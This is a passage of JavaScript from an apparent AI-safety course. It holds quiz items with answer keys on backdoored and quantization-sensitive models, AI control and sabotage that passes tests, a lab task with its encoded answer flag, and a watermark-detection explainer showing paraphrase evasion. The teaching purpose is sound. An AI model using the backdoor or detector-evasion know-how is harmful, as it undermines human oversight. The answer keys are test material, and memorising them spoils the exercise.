 {q:"A model passes safety evals at fp16 but misbehaves as int8. What's the control?",o:["Use fp32 everywhere","Evaluate the quantized artefact you actually deploy","Retrain","Ignore it"],a:1,why:"Egashira et al., NeurIPS 2024."},
 {q:"A community LoRA adapter looks good on its own benchmark. What should happen before you publish a merge?",o:["Nothing","Test the merged model on trigger suites and diff its behaviour against the base","Increase alpha","Quantize it"],a:1,why:"Merge-time backdoors activate only after merging."},
 {q:"Where should a robot's safety limits be enforced?",o:["In the planner's prompt","In the controller below the model: keep-out zones, force limits, e-stop","In the camera","Nowhere"],a:1,why:"An interlock doesn't need to know the plan was jailbroken."},
 {q:"What does AI control assume?",o:["The model is aligned","The model might be trying to subvert you, so the protocol must hold anyway","Humans review everything","Tests catch everything"],a:1,why:"Trusted monitoring plus a limited audit budget."},
 {q:"In the lab, why do tests alone fail to catch sabotage?",o:["Tests are slow","The backdoored functions pass every test","There are no tests","Tests are random"],a:1,why:"Tests check intended behaviour, not added behaviour."}
],
task:{html:`Run the Level 39 notebook. When every attack fails, every job works and the ablation holds, the last cell prints a flag. Paste it below, then write up one risk for your own organisation with frontier-risks-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3t0ZXN0X3doYXRfeW91X3NoaXBfY29udHJvbF9iZWxvd190aGVfbW9kZWx9"}
};

/* =========================================================================================
   EXPLAINERS (Unit 8)
   ========================================================================================= */
A.explainers.wmz=el=>{
 el.innerHTML=`<div class="tierq"><label><span>Tokens</span><input class="field" type="number" min="20" value="300" data-k="n"></label><label><span>Green-token share in watermarked text (%)</span><input class="field" type="number" min="50" max="100" value="90" data-k="g"></label><label><span>Share of tokens paraphrased (%)</span><input class="field" type="range" min="0" max="100" value="0" data-k="p"></label></div><div class="trires" data-o="r"></div>`;
 const v=k=>+el.querySelector(`[data-k="${k}"]`).value||0;
 const draw=()=>{const n=Math.max(20,v("n")),g=v("g")/100,p=v("p")/100;const share=g*(1-p)+0.5*p;const z=(share*n-0.5*n)/Math.sqrt(n*0.25);
  const o=el.querySelector('[data-o="r"]');const det=z>4;o.className="trires "+(det?"ok":"bad");
  o.innerHTML=`Expected green share ${(share*100).toFixed(0)}%, z = <b>${z.toFixed(1)}</b>. ${det?"Detected as watermarked (z &gt; 4).":"Below the threshold: the detector says \"not AI\". That is not evidence the text is human."}`;};
 el.addEventListener("input",draw);draw();
};
})();
